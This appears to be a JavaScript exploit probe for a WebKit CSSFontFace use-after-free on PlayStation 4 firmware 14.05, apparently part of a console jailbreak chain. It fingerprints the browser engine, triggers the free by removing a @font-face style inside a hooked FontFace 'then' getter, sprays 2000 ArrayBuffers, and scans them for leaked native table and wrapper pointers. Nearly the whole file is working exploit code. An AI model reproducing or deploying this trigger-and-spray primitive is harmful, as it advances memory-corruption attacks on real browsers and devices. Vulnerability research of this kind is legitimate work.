/* 14.05 WebKit probe: engine fingerprint + CSSFontFace FontFaceSet::load UAF
 * test (WebKit bug 312202 / PS5 14.00-14.10 chain primitive).
 *
 * Strategy:
 *  1. log JS feature fingerprint + UA so we can pin the WebKit-1400 lineage,
 *     then flush the relay BEFORE touching the trigger (survives a tab crash).
 *  2. replicate the PS5 14.00/14.10 trigger: install a FontFace.prototype.then
 *     getter, call document.fonts.load("1em a, x","AB"); when the getter fires
 *     inside FontFaceSet::load, remove the @font-face style + force layout
 *     (frees the CSS-connected CSSFontFace on pre-fix builds), then spray
 *     2000 x ArrayBuffer(192) carriers filled like galberik make_face_carrier.
 *  3. after load settles, scan the carriers. Native reuse of a reclaimed
 *     carrier writes TABLE(0x58)/WRAPPER(0x68) pointers -> mutation = bug is
 *     alive on PS4 14.05. No mutation = either patched or reclaim miss.
 */
(function () {
  "use strict";

  var CARRIERS = 2000;
  var CARRIER_SIZE = 192;
  var MAX_OP_OFFSET = 100;
  var STATUS_OFFSET = 130;
  var ID_OFFSET = 168;
  var TABLE_OFFSET = 88;
  var WRAPPER_OFFSET = 104;
  var OP_COUNT_OFFSET = 96;

  function has(obj, name) {
    try { return typeof obj[name] === "function"; } catch (e) { return false; }
  }
  function feats() {
    var out = [];
    function add(k, fn) {
      var v = false;
      try { v = !!fn(); } catch (e) { v = false; }
      out.push(k + "=" + (v ? 1 : 0));
    }
    add("groupBy", function () { return typeof Object.groupBy; });
    add("mapGroupBy", function () { return typeof Map.groupBy; });
    add("withResolvers", function () { return typeof Promise.withResolvers; });
    add("promiseTry", function () { return typeof Promise.try; });
    add("fromAsync", function () { return typeof Array.fromAsync; });
    add("iterator", function () { return typeof Iterator === "function" && typeof Iterator.prototype.map === "function"; });
    add("setUnion", function () { return has(Set.prototype, "union"); });
    add("setDiff", function () { return has(Set.prototype, "difference"); });
    add("setInter", function () { return has(Set.prototype, "intersection"); });
    add("setIsSub", function () { return has(Set.prototype, "isSubsetOf"); });
    add("abTransfer", function () { return has(ArrayBuffer.prototype, "transfer"); });
    add("abResize", function () { return has(ArrayBuffer.prototype, "resize"); });
    add("isWellFormed", function () { return has(String.prototype, "isWellFormed"); });
    add("reEscaper", function () { return typeof RegExp.escape; });
    add("reVFlag", function () { new RegExp("", "v"); return true; });
    add("urlParse", function () { return typeof URL.parse; });
    add("urlCanParse", function () { return typeof URL.canParse; });
    add("f16", function () { return typeof Float16Array; });
    add("sumPrecise", function () { return typeof Math.sumPrecise; });
    add("errIsError", function () { return typeof Error.isError; });
    add("fromBase64", function () { return has(Uint8Array, "fromBase64"); });
    add("durFmt", function () { return typeof Intl.DurationFormat; });
    add("temporal", function () { return typeof Temporal; });
    add("structClone", function () { return typeof structuredClone; });
    add("weakRef", function () { return typeof WeakRef; });
    add("finReg", function () { return typeof FinalizationRegistry; });
    add("wasm", function () { return typeof WebAssembly; });
    add("offscreen", function () { return typeof OffscreenCanvas; });
    add("webgl2", function () { var c = document.createElement("canvas"); return !!(c.getContext("webgl2") || c.getContext("webgl")); });
    add("audio", function () { return typeof AudioContext || typeof webkitAudioContext; });
    add("idb", function () { return typeof indexedDB; });
    add("sw", function () { return navigator.serviceWorker && typeof navigator.serviceWorker === "object"; });
    add("sab", function () { return typeof SharedArrayBuffer; });
    add("worker", function () { return typeof Worker; });
    add("msgch", function () { return typeof MessageChannel; });
    add("bigint", function () { return typeof BigInt; });
    add("uuid", function () { return !!(crypto && crypto.randomUUID); });
    add("segmenter", function () { return typeof Intl.Segmenter; });
    add("toSorted", function () { return has(Array.prototype, "toSorted"); });
    add("findLast", function () { return has(Array.prototype, "findLast"); });
    add("objHasOwn", function () { return has(Object, "hasOwn"); });
    add("fontFace", function () { return typeof FontFace; });
    add("fontFaceSet", function () { return typeof FontFaceSet; });
    add("fontsLoad", function () { return !!(document.fonts && has(document.fonts, "load")); });
    add("fontsCheck", function () { return !!(document.fonts && has(document.fonts, "check")); });
    add("sendBeacon", function () { return !!(navigator.sendBeacon); });
    add("fetch", function () { return typeof fetch; });
    return out.join(" ");
  }

  function put32(v, off, x) {
    v[off] = x & 255;
    v[off + 1] = (x >>> 8) & 255;
    v[off + 2] = (x >>> 16) & 255;
    v[off + 3] = (x >>> 24) & 255;
  }
  function qword(v, off) {
    var x = 0n;
    for (var i = 7; i >= 0; i--) x = (x << 8n) | BigInt(v[off + i]);
    return x;
  }
  function hex64(x) {
    return "0x" + x.toString(16).padStart(16, "0");
  }

  function run(mark) {
    function log(tag, detail) {
      try { mark(tag, detail == null ? "" : String(detail)); } catch (e) {}
    }
    function flush() {
      try { if (window.PHLog && window.PHLog.flushRelay) window.PHLog.flushRelay(); } catch (e) {}
    }

    log("FP-UA", (navigator.userAgent || "unknown") + " | app=" + (navigator.appVersion || "?"));
    log("FP-FEAT", feats());
    flush();

    if (typeof FontFace === "undefined" || !document.fonts || typeof document.fonts.load !== "function") {
      log("FONT-ENV", "missing FontFace/document.fonts.load");
      flush();
      return Promise.resolve(false);
    }

    var carriers = [];
    var carrierIds = [];
    var thenGetterFired = 0;
    var thenJobCalled = 0;
    var thenFace = null;
    var styleEl = null;
    var faceFromStyle = null;
    var probeFace = null;
    var fontSets = [];
    var startedAt = Date.now();
    var scanDone = false;

    try {
      fontSets.push(new FontFaceSet([]));
      fontSets.push(new FontFaceSet([]));
      fontSets.push(new FontFaceSet([]));
    } catch (eSets) {
      log("FONT-SET-ERR", (eSets && eSets.name) + ":" + (eSets && eSets.message));
    }

    try {
      probeFace = new FontFace("a", "local(Helvetica)", { unicodeRange: "U+0041" });
      document.fonts.add(probeFace);
      void probeFace.loaded;
      styleEl = document.createElement("style");
      styleEl.textContent = "@font-face{font-family:x;src:local(Arial);unicode-range:U+0042;}";
      document.head.appendChild(styleEl);
      void document.body.offsetHeight;
      try {
        var faces = [];
        document.fonts.forEach(function (f) { faces.push(f); });
        for (var i = 0; i < faces.length; i++) if (faces[i] !== probeFace) { faceFromStyle = faces[i]; break; }
      } catch (eEnum) {}
      log("FONT-SETUP", "sets=" + fontSets.length + " styleFace=" + (faceFromStyle ? "yes" : "no") + " status=" + (faceFromStyle ? faceFromStyle.status : "?"));
    } catch (eSetup) {
      log("FONT-SETUP-ERR", (eSetup && eSetup.name) + ":" + (eSetup && eSetup.message));
      flush();
      return Promise.resolve(false);
    }

    function scanNow(tag) {
      if (scanDone) return;
      scanDone = true;
      var modified = 0;
      var tableNonZero = 0;
      var wrapperNonZero = 0;
      var opMismatch = 0;
      var details = [];
      for (var i = 0; i < carriers.length; i++) {
        var v = carriers[i];
        var id = carrierIds[i];
        var diffs = [];
        var changed = 0;
        for (var o = 0; o < CARRIER_SIZE; o++) {
          var exp = 0;
          if (o === MAX_OP_OFFSET) exp = 0x00;
          else if (o === MAX_OP_OFFSET + 1) exp = 0x02;
          else if (o === STATUS_OFFSET) exp = 3;
          else if (o >= ID_OFFSET && o <= ID_OFFSET + 3) exp = (id >>> (8 * (o - ID_OFFSET))) & 255;
          if (v[o] !== exp) {
            changed++;
            if (diffs.length < 10) diffs.push(o + "=" + v[o].toString(16));
          }
        }
        var t = qword(v, TABLE_OFFSET);
        var w = qword(v, WRAPPER_OFFSET);
        if (t !== 0n) tableNonZero++;
        if (w !== 0n) wrapperNonZero++;
        if (v[MAX_OP_OFFSET] !== 0 || v[MAX_OP_OFFSET + 1] !== 2 || v[MAX_OP_OFFSET + 2] !== 0 || v[MAX_OP_OFFSET + 3] !== 0) opMismatch++;
        if (changed) {
          modified++;
          if (details.length < 8) {
            details.push(
              "i" + i + "[" + diffs.join(",") + "]" +
              " t=" + hex64(t) + " w=" + hex64(w) +
              " op=" + (v[OP_COUNT_OFFSET] | (v[OP_COUNT_OFFSET + 1] << 8) | (v[OP_COUNT_OFFSET + 2] << 16) | (v[OP_COUNT_OFFSET + 3] << 24)) +
              " st=" + v[STATUS_OFFSET]
            );
          }
        }
      }
      var verdict = modified > 0 ? "MUTATION" : "CLEAN";
      log(
        "FONT-SCAN-" + verdict,
        "tag=" + tag + " carriers=" + carriers.length +
        " modified=" + modified + " tableNZ=" + tableNonZero + " wrapNZ=" + wrapperNonZero +
        " opBad=" + opMismatch + " thenGetter=" + thenGetterFired + " thenJob=" + thenJobCalled +
        " ms=" + (Date.now() - startedAt) +
        (details.length ? " | " + details.join(" ; ") : "")
      );
      flush();
    }

    try {
      Object.defineProperty(FontFace.prototype, "then", {
        configurable: true,
        get: function () {
          if (thenGetterFired) return undefined;
          thenGetterFired = 1;
          thenFace = this;
          try {
            if (styleEl && styleEl.parentNode) styleEl.parentNode.removeChild(styleEl);
            void document.body.offsetHeight;
            void document.documentElement.offsetHeight;
          } catch (eRm) {
            log("FONT-REMOVE-ERR", (eRm && eRm.name) + ":" + (eRm && eRm.message));
          }
          try {
            for (var i = 0; i < CARRIERS; i++) {
              var ab = new ArrayBuffer(CARRIER_SIZE);
              var v = new Uint8Array(ab);
              var id = (0x63000000 + i) >>> 0;
              put32(v, MAX_OP_OFFSET, 512);
              v[STATUS_OFFSET] = 3;
              put32(v, ID_OFFSET, id);
              carriers.push(v);
              carrierIds.push(id);
            }
          } catch (eSpray) {
            log("FONT-SPRAY-ERR", (eSpray && eSpray.name) + ":" + (eSpray && eSpray.message));
          }
          log("FONT-THEN-GETTER", "fired=1 carriers=" + carriers.length + " styleRemoved=" + (styleEl && !styleEl.parentNode ? 1 : 0));
          flush();
          return function (resolve, reject) {
            thenJobCalled = 1;
            log("FONT-THEN-JOB", "called=1");
            try {
              if (typeof resolve === "function") resolve(thenFace);
            } catch (eRes) {
              log("FONT-RESOLVE-ERR", (eRes && eRes.name) + ":" + (eRes && eRes.message));
            }
          };
        },
        set: function () {},
      });
    } catch (eDef) {
      log("FONT-DEFINE-ERR", (eDef && eDef.name) + ":" + (eDef && eDef.message));
      flush();
      return Promise.resolve(false);
    }

    var settled = false;
    function finish(tag) {
      if (settled) return;
      settled = true;
      scanNow(tag);
    }

    try {
      var p = document.fonts.load("1em a, x", "AB");
      log("FONT-LOAD-CALLED", "promise=" + (p && typeof p.then));
      p.then(
        function (loaded) {
          log("FONT-LOAD-RESOLVED", "faces=" + (loaded ? loaded.length : "null"));
          finish("resolve");
        },
        function (err) {
          log("FONT-LOAD-REJECTED", (err && err.name) + ":" + (err && err.message));
          finish("reject");
        }
      );
    } catch (eLoad) {
      log("FONT-LOAD-THREW", (eLoad && eLoad.name) + ":" + (eLoad && eLoad.message));
    }

    return new Promise(function (resolve) {
      setTimeout(function () { finish("t3000"); resolve(true); }, 3000);
      setTimeout(function () { finish("t9000"); }, 9000);
    });
  }

  window.__runFontProbe = run;
})();
